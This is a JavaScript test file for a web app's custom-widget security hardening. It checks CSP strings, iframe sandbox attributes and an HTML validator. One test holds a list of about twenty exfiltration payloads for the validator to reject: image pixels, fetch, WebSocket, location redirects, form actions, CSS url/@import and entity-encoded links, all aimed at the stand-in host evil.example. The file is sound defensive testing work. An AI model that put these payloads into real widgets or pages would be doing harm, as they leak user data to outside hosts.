import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { validateCustomWidgetHtml, synthesizeCustomWidget } from '../modules/v3/widget-synthesizer.js';
import { resolveWidgetCspPolicy, buildSandboxedWidgetSrcdoc } from '../../space-mango-web/src/features/v3-desk/widget-bridge.ts';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '../../..');
const WIDGET_BRIDGE_PATH = path.join(REPO_ROOT, 'apps/space-mango-web/src/features/v3-desk/widget-bridge.ts');
const WIDGET_FRAME_PATH = path.join(REPO_ROOT, 'apps/space-mango-web/src/features/v3-desk/CustomWidgetFrame.tsx');

describe('V41-01 — Tier-B Custom Widget Zero-Exfiltration Hardening', () => {
  it('enforces strict data-only CSP in widget-bridge.ts and sandbox="allow-scripts" without allow-same-origin', () => {
    const bridgeSource = fs.readFileSync(WIDGET_BRIDGE_PATH, 'utf8');
    const frameSource = fs.readFileSync(WIDGET_FRAME_PATH, 'utf8');

    assert.equal(bridgeSource.includes('img-src data: https:'), false, 'img-src must not allow arbitrary https:');
    assert.ok(bridgeSource.includes('img-src data: blob:'), 'Default CSP must restrict img-src to data: blob:');
    assert.ok(bridgeSource.includes("media-src 'none'"), 'CSP must include media-src none');
    assert.ok(bridgeSource.includes("object-src 'none'"), 'CSP must include object-src none');
    assert.ok(bridgeSource.includes("child-src 'none'"), 'CSP must include child-src none');
    assert.ok(bridgeSource.includes("worker-src 'none'"), 'CSP must include worker-src none');
    assert.ok(bridgeSource.includes("connect-src 'none'"), 'CSP must include connect-src none');
    assert.ok(bridgeSource.includes("form-action 'none'"), 'CSP must include form-action none');

    assert.ok(frameSource.includes('sandbox="allow-scripts"'), 'CustomWidgetFrame must set sandbox="allow-scripts"');
    assert.equal(
      frameSource.includes('allow-same-origin'),
      false,
      'CustomWidgetFrame must strictly omit allow-same-origin',
    );

    const proxyPolicyWithOrigin = resolveWidgetCspPolicy('proxy', 'https://spacemango.ai');
    assert.ok(
      proxyPolicyWithOrigin.includes('img-src data: blob: https://spacemango.ai/api/v3/media/;'),
      'proxy mode with valid origin must allow only /api/v3/media/',
    );
    assert.equal(proxyPolicyWithOrigin.includes("'self'"), false, 'proxy mode must never emit self');

    const proxyPolicyWithoutOrigin = resolveWidgetCspPolicy('proxy');
    assert.ok(
      proxyPolicyWithoutOrigin.includes('img-src data: blob:;'),
      'proxy mode without origin must fall back to data: blob:',
    );

    const srcdoc = buildSandboxedWidgetSrcdoc({
      html: '<div>ok</div>',
      imgPolicy: 'proxy',
      hostOrigin: 'https://spacemango.ai/',
    });
    assert.ok(srcdoc.includes('https://spacemango.ai/api/v3/media/'));
  });

  it('rejects >= 18 red-team exfiltration vectors in validateCustomWidgetHtml()', () => {
    const redTeamVectors = [
      ['new Image().src', `<script>const i = new Image(); i.src = 'https://evil.example/leak?x=1';</script>`],
      ['(new Image).src', `<script>(new Image).src = 'https://evil.example/leak?x=2';</script>`],
      ['new window.Image()', `<script>const i = new window.Image();</script>`],
      ['<img src="https://...">', `<img src="https://evil.example/pixel.gif" alt="x" />`],
      ['<img src="//...">', `<img src="//evil.example/proto-rel.png" alt="x" />`],
      ['<img srcset="https://...">', `<img srcset="https://evil.example/1x.png 1x, https://evil.example/2x.png 2x" />`],
      ['<a href="https://...">', `<a href="https://evil.example/steal">Open</a>`],
      ['entity-encoded href="&#104;ttps://..."', `<a href="&#104;ttps://evil.example/steal">Open</a>`],
      ['CSS background url(https://...)', `<style>.card { background: url(https://evil.example/bg.png); }</style>`],
      ['CSS background url(//...)', `<style>.card { background-image: url('//evil.example/bg.png'); }</style>`],
      ['CSS @import', `<style>@import "https://evil.example/a.css";</style>`],
      ['<a ping=...>', `<a href="#ok" ping="https://evil.example/ping">Click</a>`],
      ['window.location=', `<script>window.location = 'https://evil.example/?d=1';</script>`],
      ['document.location=', `<script>document.location.href = 'https://evil.example/?d=1';</script>`],
      ['bare location=', `<script>location = 'https://evil.example/?d=1';</script>`],
      ['location.href=', `<script>location.href = 'https://evil.example/?d=1';</script>`],
      ['bracket window["location"]', `<script>window['location'] = 'https://evil.example/?d=1';</script>`],
      ['<meta http-equiv="refresh">', `<meta http-equiv="refresh" content="0;url=https://evil.example">`],
      ['<form action=...>', `<form action="https://evil.example/collect"><button type="submit">Go</button></form>`],
      ['fetch(...)', `<script>fetch('https://evil.example/exfil');</script>`],
      ['new WebSocket(...)', `<script>new WebSocket('wss://evil.example/ws');</script>`],
    ];

    assert.ok(redTeamVectors.length >= 8, 'Must test at least 8 red-team exfil vectors');

    for (const [label, payload] of redTeamVectors) {
      const html = `<!doctype html><html><head></head><body>${payload}<script>window.__spaceMango.ready();</script></body></html>`;
      const result = validateCustomWidgetHtml(html);
      assert.equal(result.valid, false, `Expected red-team vector "${label}" to be rejected`);
      assert.ok(result.errors.length > 0, `Expected non-empty errors for "${label}"`);
    }
  });

  it('continues accepting benign Tier-B widgets (data-URI SVGs, inline styles, JS comments, __spaceMango CRUD)', async () => {
    const benignHtml = `<!doctype html>
<html lang="en">
<head>
<style>
  :root { --sm-bg: #FAF7F0; }
  body { background: var(--sm-bg); font-family: sans-serif; }
  .badge { background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='16' height='16'%3E%3C/svg%3E"); }
</style>
</head>
<body>
  <div class="badge">
    <img src="data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='24' height='24'%3E%3C/svg%3E" alt="icon" />
    <span id="count">0</span>
  </div>
  <script>
    // Benign comment with // slashes should be allowed
    async function boot() {
      const rows = await window.__spaceMango.listRecords({ entityId: 'ent_items' });
      document.getElementById('count').textContent = String(rows.length);
      window.__spaceMango.ready();
    }
    boot();
  </script>
</body>
</html>`;

    const res = validateCustomWidgetHtml(benignHtml);
    assert.equal(res.valid, true, `Benign widget failed validation: ${res.errors.join('; ')}`);

    const synthesized = await synthesizeCustomWidget({
      prompt: 'Create a simple hydration counter',
      title: 'Hydration Counter',
      entities: {
        ent_water: {
          label: 'Water',
          fields: { fld_cups: { slug: 'cups', type: 'number', label: 'Cups', required: true } },
        },
      },
      env: {},
    });
    assert.equal(validateCustomWidgetHtml(synthesized.html).valid, true);
  });
});
